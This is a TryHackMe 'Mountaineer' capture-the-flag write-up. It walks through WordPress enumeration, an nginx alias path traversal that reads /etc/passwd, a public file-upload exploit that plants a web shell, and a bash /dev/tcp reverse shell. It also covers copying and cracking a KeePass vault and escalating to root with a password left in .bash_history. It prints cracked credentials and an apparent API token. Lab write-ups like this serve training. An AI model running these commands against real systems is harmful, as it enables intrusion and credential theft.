---
date: 2025-02-03T14:27:39+08:00
title : 'TryHackMe-Mountaineer'
categories:
  - Target Machine
tags:
  - tryhackme
---

```text
$ nmap -sVC -O 10.10.111.233 -p 22,80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.6 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 86:09:80:28:d4:ec:f1:f9:bc:a3:f7:bb:cc:0f:68:90 (ECDSA)
|_  256 82:5a:2d:0c:77:83:7c:ea:ae:49:37:db:03:5a:03:08 (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Welcome to nginx!
|_http-server-header: nginx/1.18.0 (Ubuntu)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Linux 4.X|2.6.X|3.X|5.X (97%)
OS CPE: cpe:/o:linux:linux_kernel:4.15 cpe:/o:linux:linux_kernel:2.6 cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:5
Aggressive OS guesses: Linux 4.15 (97%), Linux 2.6.32 - 3.13 (91%), Linux 3.10 - 4.11 (91%), Linux 3.2 - 4.14 (91%), Linux 4.15 - 5.19 (91%), Linux 5.0 - 5.14 (91%), Linux 2.6.32 - 3.10 (91%), Linux 5.4 (90%)
No exact OS matches for host (test conditions non-ideal).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ cat /etc/hosts
127.0.0.1        localhost
127.0.1.1        kali

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters

# tmp
10.10.111.233    mountaineer.thm

$ gobuster dir -u http://mountaineer.thm/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,php,txt,zip
/wordpress            (Status: 301) [Size: 178] [--> http://mountaineer.thm/wordpress/]

$ gobuster dir -u http://mountaineer.thm/wordpress -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,php,txt,zip
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://mountaineer.thm/wordpress
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Extensions:              html,php,txt,zip
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/images               (Status: 301) [Size: 178] [--> http://mountaineer.thm/wordpress/images/]
/index.php            (Status: 301) [Size: 0] [--> http://mountaineer.thm/wordpress/]
/wp-content           (Status: 301) [Size: 178] [--> http://mountaineer.thm/wordpress/wp-content/]
/wp-login.php         (Status: 200) [Size: 6486]
/license.txt          (Status: 200) [Size: 19915]
/wp-includes          (Status: 301) [Size: 178] [--> http://mountaineer.thm/wordpress/wp-includes/]
/readme.html          (Status: 200) [Size: 7399]
/wp-trackback.php     (Status: 200) [Size: 135]
/wp-admin             (Status: 301) [Size: 178] [--> http://mountaineer.thm/wordpress/wp-admin/]
/xmlrpc.php           (Status: 405) [Size: 42]
Progress: 115043 / 1102805 (10.43%)

$ wpscan --url http://mountaineer.thm/wordpress/ -e cb,dbe,u,ap --api-token a5ZYRe6esIidxKMZFUDNvanXw7eH5tUobDr8jjFMmoU

$ wpscan --url http://mountaineer.thm/wordpress/ -e cb,dbe,u,ap --api-token a5ZYRe6esIidxKMZFUDNvanXw7eH5tUobDr8jjFMmoU
Interesting Finding(s):

[+] Headers
 | Interesting Entry: Server: nginx/1.18.0 (Ubuntu)
 | Found By: Headers (Passive Detection)
 | Confidence: 100%

[+] XML-RPC seems to be enabled: http://mountaineer.thm/wordpress/xmlrpc.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
 | References:
 |  - http://codex.wordpress.org/XML-RPC_Pingback_API
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_ghost_scanner/
 |  - https://www.rapid7.com/db/modules/auxiliary/dos/http/wordpress_xmlrpc_dos/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_xmlrpc_login/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_pingback_access/

[+] WordPress readme found: http://mountaineer.thm/wordpress/readme.html
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] The external WP-Cron seems to be enabled: http://mountaineer.thm/wordpress/wp-cron.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 60%
 | References:
 |  - https://www.iplocation.net/defend-wordpress-from-ddos
 |  - https://github.com/wpscanteam/wpscan/issues/1299

[+] WordPress version 6.4.3 identified (Insecure, released on 2024-01-30).
 | Found By: Rss Generator (Passive Detection)
 |  - http://mountaineer.thm/wordpress/?feed=rss2, <generator>https://wordpress.org/?v=6.4.3</generator>
 |  - http://mountaineer.thm/wordpress/?feed=comments-rss2, <generator>https://wordpress.org/?v=6.4.3</generator>
 |
 | [!] 4 vulnerabilities identified:
 |
 | [!] Title: WP < 6.5.2 - Unauthenticated Stored XSS
 |     Fixed in: 6.4.4
 |     References:
 |      - https://wpscan.com/vulnerability/1a5c5df1-57ee-4190-a336-b0266962078f
 |      - https://wordpress.org/news/2024/04/wordpress-6-5-2-maintenance-and-security-release/
 |
 | [!] Title: WordPress < 6.5.5 - Contributor+ Stored XSS in HTML API
 |     Fixed in: 6.4.5
 |     References:
 |      - https://wpscan.com/vulnerability/2c63f136-4c1f-4093-9a8c-5e51f19eae28
 |      - https://wordpress.org/news/2024/06/wordpress-6-5-5/
 |
 | [!] Title: WordPress < 6.5.5 - Contributor+ Stored XSS in Template-Part Block
 |     Fixed in: 6.4.5
 |     References:
 |      - https://wpscan.com/vulnerability/7c448f6d-4531-4757-bff0-be9e3220bbbb
 |      - https://wordpress.org/news/2024/06/wordpress-6-5-5/
 |
 | [!] Title: WordPress < 6.5.5 - Contributor+ Path Traversal in Template-Part Block
 |     Fixed in: 6.4.5
 |     References:
 |      - https://wpscan.com/vulnerability/36232787-754a-4234-83d6-6ded5e80251c
 |      - https://wordpress.org/news/2024/06/wordpress-6-5-5/

[+] WordPress theme in use: blogarise
 | Location: http://mountaineer.thm/wordpress/wp-content/themes/blogarise/
 | Last Updated: 2025-01-20T00:00:00.000Z
 | Readme: http://mountaineer.thm/wordpress/wp-content/themes/blogarise/readme.txt
 | [!] The version is out of date, the latest version is 1.0.3
 | Style URL: http://mountaineer.thm/wordpress/wp-content/themes/blogarise/style.css?ver=6.4.3
 | Style Name: BlogArise
 | Style URI: https://themeansar.com/free-themes/blogarise/
 | Description: BlogArise is a fast, clean, modern-looking Best Responsive News Magazine WordPress theme. The theme ...
 | Author: Themeansar
 | Author URI: http://themeansar.com
 |
 | Found By: Css Style In Homepage (Passive Detection)
 |
 | Version: 0.55 (80% confidence)
 | Found By: Style (Passive Detection)
 |  - http://mountaineer.thm/wordpress/wp-content/themes/blogarise/style.css?ver=6.4.3, Match: 'Version: 0.55'

[+] Enumerating All Plugins (via Passive Methods)
[+] Checking Plugin Versions (via Passive and Aggressive Methods)

[i] Plugin(s) Identified:

[+] modern-events-calendar-lite
 | Location: http://mountaineer.thm/wordpress/wp-content/plugins/modern-events-calendar-lite/
 | Last Updated: 2022-05-10T21:06:00.000Z
 | [!] The version is out of date, the latest version is 6.5.6
 |
 | Found By: Urls In Homepage (Passive Detection)
 |
 | [!] 17 vulnerabilities identified:
 |
 | [!] Title: Modern Events Calendar Lite < 5.16.5 - Authenticated Stored Cross-Site Scripting (XSS)
 |     Fixed in: 5.16.5
 |     References:
 |      - https://wpscan.com/vulnerability/0f9ba284-5d7e-4092-8344-c68316b0146f
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-24147
 |
 | [!] Title: Modern Events Calendar Lite < 5.16.5 - Unauthenticated Events Export
 |     Fixed in: 5.16.5
 |     References:
 |      - https://wpscan.com/vulnerability/c7b1ebd6-3050-4725-9c87-0ea525f8fecc
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-24146
 |
 | [!] Title: Modern Events Calendar Lite < 5.16.5 - Authenticated Arbitrary File Upload leading to RCE
 |     Fixed in: 5.16.5
 |     References:
 |      - https://wpscan.com/vulnerability/f42cc26b-9aab-4824-8168-b5b8571d1610
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-24145
 |
 | [!] Title: Modern Events Calendar Lite < 5.16.6 - Authenticated SQL Injection
 |     Fixed in: 5.16.6
 |     References:
 |      - https://wpscan.com/vulnerability/26819680-22a8-4348-b63d-dc52c0d50ed0
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-24149
 |
 | [!] Title: Modern Events Calendar Lite < 5.22.2 - Admin+ Stored Cross-Site Scripting
 |     Fixed in: 5.22.2
 |     References:
 |      - https://wpscan.com/vulnerability/300ba418-63ed-4c03-9031-263742ed522e
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-24687
 |
 | [!] Title: Modern Events Calendar Lite < 5.22.3 - Authenticated Stored Cross Site Scripting
 |     Fixed in: 5.22.3
 |     References:
 |      - https://wpscan.com/vulnerability/576cc93d-1499-452b-97dd-80f69002e2a0
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-24716
 |
 | [!] Title: Modern Events Calendar < 6.1.5 - Unauthenticated Blind SQL Injection
 |     Fixed in: 6.1.5
 |     References:
 |      - https://wpscan.com/vulnerability/09871847-1d6a-4dfe-8a8c-f2f53ff87445
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-24946
 |
 | [!] Title: Modern Events Calendar Lite < 6.1.5 - Reflected Cross-Site Scripting
 |     Fixed in: 6.1.5
 |     References:
 |      - https://wpscan.com/vulnerability/82233588-6033-462d-b886-a8ef5ee9adb0
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-24925
 |
 | [!] Title: Modern Events Calendar Lite < 6.2.0 - Subscriber+ Category Add Leading to Stored XSS
 |     Fixed in: 6.2.0
 |     References:
 |      - https://wpscan.com/vulnerability/19c2f456-a41e-4755-912d-13683719bae6
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-25046
 |
 | [!] Title: Modern Events Calendar Lite < 6.4.0 - Contributor+ Stored Cross Site Scripting
 |     Fixed in: 6.4.0
 |     References:
 |      - https://wpscan.com/vulnerability/0eb40cd5-838e-4b53-994d-22cf7c8a6c50
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2022-0364
 |
 | [!] Title: Modern Events Calendar Lite < 6.5.2 - Admin+ Stored Cross-Site Scripting
 |     Fixed in: 6.5.2
 |     References:
 |      - https://wpscan.com/vulnerability/ef2843d0-f84d-4093-a08b-342ed0848914
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2022-27848
 |
 | [!] Title: Modern Events Calendar Lite < 6.3.0 - Authenticated Stored Cross-Site Scripting
 |     Fixed in: 6.3.0
 |     References:
 |      - https://wpscan.com/vulnerability/a614adad-6b3c-4566-b615-9dfcbdbed514
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2022-30533
 |      - https://jvn.jp/en/jp/JVN04155116/
 |
 | [!] Title: Modern Events Calendar Lite < 6.4.7 - Reflected Cross-Site Scripting
 |     Fixed in: 6.4.7
 |     Reference: https://wpscan.com/vulnerability/4ecf4232-0a0f-4d20-981d-fd0f697d96a9
 |
 | [!] Title: Modern Events Calendar lite < 6.5.2 - Admin+ Stored XSS
 |     Fixed in: 6.5.2
 |     References:
 |      - https://wpscan.com/vulnerability/c7feceef-28f1-4cac-b124-4b95e3f17b07
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2023-1400
 |
 | [!] Title: Modern Events Calendar lite < 7.1.0 - Authenticated (Admin+) Stored Cross-Site Scripting
 |     Fixed in: 7.1.0
 |     References:
 |      - https://wpscan.com/vulnerability/0b4286db-6c6f-4426-9506-314bf78e4905
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2023-4021
 |      - https://www.wordfence.com/threat-intel/vulnerabilities/id/f213fb42-5bab-4017-80ea-ce6543031af2
 |
 | [!] Title: Modern Events Calendar <= 7.11.0 - Authenticated (Subscriber+) Arbitrary File Upload
 |     Fixed in: 7.12.0
 |     References:
 |      - https://wpscan.com/vulnerability/2e33db28-12b1-43ea-845c-0f71e33ab8ae
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2024-5441
 |      - https://www.wordfence.com/threat-intel/vulnerabilities/id/0c007090-9d9b-4ee7-8f77-91abd4373051
 |
 | [!] Title: Modern Events Calendar <= 7.12.1 - Subscriber+ Server Side Request Forgery
 |     Fixed in: 7.13.0
 |     References:
 |      - https://wpscan.com/vulnerability/f43e294c-4fc2-4d9c-82b3-6551690f1b82
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2024-6522
 |      - https://www.wordfence.com/threat-intel/vulnerabilities/id/00bf8f2f-6ab4-4430-800b-5b97abe7589e
 |
 | Version: 5.16.2 (100% confidence)
 | Found By: Readme - Stable Tag (Aggressive Detection)
 |  - http://mountaineer.thm/wordpress/wp-content/plugins/modern-events-calendar-lite/readme.txt
 | Confirmed By: Change Log (Aggressive Detection)
 |  - http://mountaineer.thm/wordpress/wp-content/plugins/modern-events-calendar-lite/changelog.txt, Match: '5.16.2'

[+] Enumerating Config Backups (via Passive and Aggressive Methods)
 Checking Config Backups - Time: 00:00:10 <=========================================> (137 / 137) 100.00% Time: 00:00:10

[i] No Config Backups Found.

[+] Enumerating DB Exports (via Passive and Aggressive Methods)
 Checking DB Exports - Time: 00:00:04 <===============================================> (75 / 75) 100.00% Time: 00:00:04

[i] No DB Exports Found.

[+] Enumerating Users (via Passive and Aggressive Methods)
 Brute Forcing Author IDs - Time: 00:00:03 <==========================================> (10 / 10) 100.00% Time: 00:00:03

[i] User(s) Identified:

[+] ChoOyu
 | Found By: Author Posts - Display Name (Passive Detection)
 | Confirmed By:
 |  Rss Generator (Passive Detection)
 |  Login Error Messages (Aggressive Detection)

[+] Everest
 | Found By: Author Posts - Display Name (Passive Detection)
 | Confirmed By:
 |  Rss Generator (Passive Detection)
 |  Login Error Messages (Aggressive Detection)

[+] MontBlanc
 | Found By: Author Posts - Display Name (Passive Detection)
 | Confirmed By:
 |  Rss Generator (Passive Detection)
 |  Login Error Messages (Aggressive Detection)

[+] admin
 | Found By: Author Posts - Display Name (Passive Detection)
 | Confirmed By:
 |  Rss Generator (Passive Detection)
 |  Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 |  Login Error Messages (Aggressive Detection)

[+] everest
 | Found By: Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 | Confirmed By: Login Error Messages (Aggressive Detection)

[+] montblanc
 | Found By: Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 | Confirmed By: Login Error Messages (Aggressive Detection)

[+] chooyu
 | Found By: Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 | Confirmed By: Login Error Messages (Aggressive Detection)

[+] k2
 | Found By: Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 | Confirmed By: Login Error Messages (Aggressive Detection)

[+] WPScan DB API OK
 | Plan: free
 | Requests Done (during the scan): 3
 | Requests Remaining: 22
```

绕过一下

```text
$ curl http://mountaineer.thm/wordpress/images../etc/passwd -s -q | grep sh$
root:x:0:0:root:/root:/bin/bash
vagrant:x:1000:1000:vagrant:/home/vagrant:/bin/bash
manaslu:x:1002:1002::/home/manaslu:/bin/bash
annapurna:x:1003:1003::/home/annapurna:/bin/bash
makalu:x:1004:1004::/home/makalu:/bin/bash
kangchenjunga:x:1006:1006::/home/kangchenjunga:/bin/bash
everest:x:1010:1010::/home/everest:/bin/bash
lhotse:x:1011:1011::/home/lhotse:/bin/bash
nanga:x:1012:1012::/home/nanga:/bin/bash
k2:x:1013:1013::/home/k2:/bin/bash

$ curl http://mountaineer.thm/wordpress/images../etc/nginx/sites-available/default -s -q
...
# Default server configuration
#
server {
listen 80 default_server;
listen [::]:80 default_server;
server_name mountaineer.thm adminroundcubemail.mountaineer.thm;
client_max_body_size 20M;
# SSL configuration
#
# listen 443 ssl default_server;
# listen [::]:443 ssl default_server;
#
# Note: You should disable gzip for SSL traffic.
# See: https://bugs.debian.org/773332
#
# Read up on ssl_ciphers to ensure a secure configuration.
# See: https://bugs.debian.org/765782
#
# Self signed certs generated by the ssl-cert package
# Don't use them in a production server!
#
# include snippets/snakeoil.conf;

root /var/www/html;

# Add index.php to the list if you are using PHP
index index.php index.html index.htm index.nginx-debian.html;

server_name _;

location / {
# First attempt to serve request as file, then
# as directory, then fall back to displaying a 404.
# try_files $uri $uri/ =404;
try_files $uri $uri/ /index.php?$args;
}

# pass PHP scripts to FastCGI server
#
location ~ \.php$ {
               include snippets/fastcgi-php.conf;
        #
        #       # With php-fpm (or other unix sockets):
               fastcgi_pass unix:/run/php/php8.1-fpm.sock;
        #       # With php-cgi (or other tcp sockets):
        #       fastcgi_pass 127.0.0.1:9000;
        }

location /wordpress/images {
            alias /media/;
        }

# deny access to .htaccess files, if Apache's document root
# concurs with nginx's one
#
#location ~ /\.ht {
#        deny all;
#}
}


# Virtual Host configuration for example.com
#
# You can move that to a different file under sites-available/ and symlink that
# to sites-enabled/ to enable it.
#
#server {
#        listen 80;
#        listen [::]:80;
#
#        server_name example.com;
#
#        root /var/www/example.com;
#        index index.html;
#
#        location / {
#                try_files $uri $uri/ =404;
#        }
#}
```

![截图 1](assets/001.png)

有效cred: k2:k2

![截图 2](assets/002.png)

![截图 3](assets/003.png)

![截图 4](assets/004.png)

```text
dr0wss@@p

$ git clone https://github.com/dnr6419/CVE-2021-24145.git
$ python3 poc.py -T mountaineer.thm -P 80 -U /wordpress/ -u k2 -p dr0wss@@p
[+] Authentication successfull !
[+] Shell Uploaded to: http://mountaineer.thm:80/wordpress//wp-content/uploads/shell.php
```

![截图 5](assets/005.png)

```text
p0wny@shell:â¦/wp-content/uploads# bash -c "bash -i >& /dev/tcp/10.8.33.86/1234 0>&1"

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [10.8.33.86] from (UNKNOWN) [10.10.111.233] 51956
bash: cannot set terminal process group (682): Inappropriate ioctl for device
bash: no job control in this shell
www-data@mountaineer:~/html/wordpress/wp-content/uploads$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@mountaineer:~/html/wordpress/wp-content/uploads$ ls /home
annapurna  everest  k2        kangchenjunga  lhotse  makalu  manaslu        nanga  vagrant

www-data@mountaineer:~/html/wordpress/wp-content/uploads$ su k2
Password:k2

k2@mountaineer:~$ id
uid=1013(k2) gid=1013(k2) groups=1013(k2)

k2@mountaineer:~/mail$ cat Sent
From k2@mountaineer  Sat Apr 06 07:26:13 2024
MIME-Version: 1.0
Date: Sat, 06 Apr 2024 03:26:13 -0400
From: k2 <k2@localhost>
To: lhotse@localhost.thm
Subject: Getting to know you!
Message-ID: <cf409ec2e3fb071c48775daa3715e24c@adminroundcubemail.mountaineer.thm>
X-Sender: k2@localhost
Content-Type: text/plain; charset=US-ASCII;
 format=flowed
Content-Transfer-Encoding: 7bit
X-IMAPbase: 1712388336 0000000001
X-UID: 1
Status: RO
X-Keywords:
Content-Length: 406

Dear Lhotse,

We've noticed your consistent warnings about security risks, and we
believe it's time to get to know you better. As mountains, we've
compiled a list of what we know about you so far:

First Name: Mount
Surname: Lhotse
Nickname: MrSecurity
Birthdate: May 18, 1956
Pet's Name: Lhotsy
Company Name: BestMountainsInc
We're eager to deepen our understanding of you!

Warm regards,
The Mountains

k2@mountaineer:~/mail$ ls -laR ~/.. 2>/dev/null
/home/k2/..:
total 44
drwxr-xr-x 11 root    root    4096 Mar 16  2024 .
drwxr-xr-x 21 root    root    4096 Mar 16  2024 ..
drwxr-xr-x  2 root    root    4096 Apr  6  2024 annapurna
drwxr-xr-x  2 root    root    4096 Apr  6  2024 everest
drwxr-xr-x  3 k2      k2      4096 Apr  6  2024 k2
drwxr-xr-x  2 root    root    4096 Mar 18  2024 kangchenjunga
drwxr-xr-x  3 lhotse  lhotse  4096 Apr  6  2024 lhotse
drwxr-xr-x  2 root    root    4096 Apr  6  2024 makalu
drwxr-xr-x  2 root    root    4096 Apr  6  2024 manaslu
drwxr-xr-x  3 nanga   nanga   4096 Apr  6  2024 nanga
drwxr-x---  5 vagrant vagrant 4096 Apr  6  2024 vagrant

/home/k2/../annapurna:
total 8
drwxr-xr-x  2 root root 4096 Apr  6  2024 .
drwxr-xr-x 11 root root 4096 Mar 16  2024 ..
lrwxrwxrwx  1 root root    9 Apr  6  2024 .bash_history -> /dev/null

/home/k2/../everest:
total 8
drwxr-xr-x  2 root root 4096 Apr  6  2024 .
drwxr-xr-x 11 root root 4096 Mar 16  2024 ..
lrwxrwxrwx  1 root root    9 Apr  6  2024 .bash_history -> /dev/null

/home/k2/../k2:
total 12
drwxr-xr-x  3 k2   k2   4096 Apr  6  2024 .
drwxr-xr-x 11 root root 4096 Mar 16  2024 ..
lrwxrwxrwx  1 root root    9 Apr  6  2024 .bash_history -> /dev/null
drwx------  3 k2   k2   4096 Apr  6  2024 mail

/home/k2/../k2/mail:
total 20
drwx------ 3 k2 k2 4096 Apr  6  2024 .
drwxr-xr-x 3 k2 k2 4096 Apr  6  2024 ..
drwx------ 4 k2 k2 4096 Apr  6  2024 .imap
-rw------- 1 k2 k2  941 Apr  6  2024 Sent
-rw------- 1 k2 k2   10 Apr  6  2024 .subscriptions

/home/k2/../k2/mail/.imap:
total 28
drwx------ 4 k2 k2 4096 Apr  6  2024 .
drwx------ 3 k2 k2 4096 Apr  6  2024 ..
-rw------- 1 k2 k2 1380 Apr  6  2024 dovecot.list.index.log
-rw------- 1 k2 k2   24 Apr  6  2024 dovecot.mailbox.log
-rw------- 1 k2 k2    8 Apr  6  2024 dovecot-uidvalidity
-r--r--r-- 1 k2 k2    0 Apr  6  2024 dovecot-uidvalidity.6610f8f0
drwx------ 2 k2 k2 4096 Mar 16  2024 INBOX
drwx------ 2 k2 k2 4096 Apr  6  2024 Sent

/home/k2/../k2/mail/.imap/INBOX:
total 16
drwx------ 2 k2 k2 4096 Mar 16  2024 .
drwx------ 4 k2 k2 4096 Apr  6  2024 ..
-rw------- 1 k2 k2 2888 Feb  3 07:48 dovecot.index.cache
-rw------- 1 k2 k2 2380 Feb  3 07:48 dovecot.index.log

/home/k2/../k2/mail/.imap/Sent:
total 16
drwx------ 2 k2 k2 4096 Apr  6  2024 .
drwx------ 4 k2 k2 4096 Apr  6  2024 ..
-rw------- 1 k2 k2 1608 Apr  6  2024 dovecot.index.cache
-rw------- 1 k2 k2  968 Apr  6  2024 dovecot.index.log

/home/k2/../kangchenjunga:
total 20
drwxr-xr-x  2 root          root          4096 Mar 18  2024 .
drwxr-xr-x 11 root          root          4096 Mar 16  2024 ..
-rw-r-----  1 kangchenjunga kangchenjunga  303 Mar 18  2024 .bash_history
-rw-r-----  1 root          kangchenjunga   33 Mar 16  2024 local.txt
-rw-r-----  1 kangchenjunga kangchenjunga  216 Mar 16  2024 mynotes.txt

/home/k2/../lhotse:
total 16
drwxr-xr-x  3 lhotse lhotse 4096 Apr  6  2024 .
drwxr-xr-x 11 root   root   4096 Mar 16  2024 ..
-rwxrwxrwx  1 lhotse lhotse 2302 Apr  6  2024 Backup.kdbx
lrwxrwxrwx  1 root   root      9 Apr  6  2024 .bash_history -> /dev/null
drwx------  3 lhotse lhotse 4096 Mar 16  2024 mail

/home/k2/../makalu:
total 8
drwxr-xr-x  2 root root 4096 Apr  6  2024 .
drwxr-xr-x 11 root root 4096 Mar 16  2024 ..
lrwxrwxrwx  1 root root    9 Apr  6  2024 .bash_history -> /dev/null

/home/k2/../manaslu:
total 8
drwxr-xr-x  2 root root 4096 Apr  6  2024 .
drwxr-xr-x 11 root root 4096 Mar 16  2024 ..
lrwxrwxrwx  1 root root    9 Apr  6  2024 .bash_history -> /dev/null

/home/k2/../nanga:
total 16
drwxr-xr-x  3 nanga nanga 4096 Apr  6  2024 .
drwxr-xr-x 11 root  root  4096 Mar 16  2024 ..
lrwxrwxrwx  1 root  root     9 Apr  6  2024 .bash_history -> /dev/null
drwx------  3 nanga nanga 4096 Mar 16  2024 mail
-rw-rw-r--  1 nanga nanga  335 Mar 18  2024 ToDo.txt

k2@mountaineer:/home$ scp lhotse/Backup.kdbx dingtom@10.8.33.86:/home/dingtom

$ git clone https://github.com/Mebus/cupp.git
$ python3 cupp.py -i
> First Name: Mount
> Surname: Lhotse
> Nickname: MrSecurity
> Birthdate (DDMMYYYY): 18051956


> Partners) name:
> Partners) nickname:
> Partners) birthdate (DDMMYYYY):


> Child's name:
> Child's nickname:
> Child's birthdate (DDMMYYYY):


> Pet's name: Lhotsy
> Company name: BestMountainsInc


> Do you want to add some key words about the victim? Y/[N]:
> Do you want to add special chars at the end of words? Y/[N]:
> Do you want to add some random numbers at the end of words? Y/[N]:
> Leet mode? (i.e. leet = 1337) Y/[N]:

[+] Now making a dictionary...
[+] Sorting list and removing duplicates...
[+] Saving dictionary to mount.txt, counting 2214 words.
> Hyperspeed Print? (Y/n) :
[+] Now load your pistolero with mount.txt and shoot! Good luck!

$ keepass2john Backup.kdbx > kdbx.hash
$ john --wordlist=tools/social-engineering/cupp/mount.txt kdbx.hash
Lhotse56185      (Backup)
```

![截图 6](assets/006.png)

```text
User Name:Password
Michael321:12345
kangchenjunga:J9f4z7tQlqsPhbf2nlaekD5vzn4yBfpdwUdawmtV
mblanc:GOqNCpo6o38U7JX3PTp0

k2@mountaineer:/home$ su kangchenjunga
Password: J9f4z7tQlqsPhbf2nlaekD5vzn4yBfpdwUdawmtV

kangchenjunga@mountaineer:~$ id
uid=1006(kangchenjunga) gid=1006(kangchenjunga) groups=1006(kangchenjunga)
kangchenjunga@mountaineer:~$ cat local.txt
97a805eb710deb97342a48092876df22

kangchenjunga@mountaineer:~$ cat mynotes.txt
Those my notes:

1. Tell root stop using my account ! It's annoying !
2. Travel to Mars sometime, I heard there are great mountains there !
3. Make my password even harder to crack ! I don't want anyone to hack me !

kangchenjunga@mountaineer:~$ cat .bash_history
ls
cd /var/www/html
nano index.html
cat /etc/passwd
ps aux
suroot
th3_r00t_of_4LL_mount41NSSSSssssss
whoami
ls -la
cd /root
ls
mkdir test
cd test
touch file1.txt
mv file1.txt ../
cd ..
rm -rf test
exit
ls
cat mynotes.txt
ls
cat .bash_history
cat .bash_history
ls -la
cat .bash_history
exit
bash
exit
kangchenjunga@mountaineer:~$ su
Password: th3_r00t_of_4LL_mount41NSSSSssssss

root@mountaineer:~# id
uid=0(root) gid=0(root) groups=0(root)
root@mountaineer:~# cat root.txt
a41824310a621855d9ed507f29eed757
```

原页链接（显示文字与地址不同）

```text
http://mountaineer.thm/wordpress%20-w%20/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
http://mountaineer.thm:80/wordpress/wp-content/uploads/shell.php
```
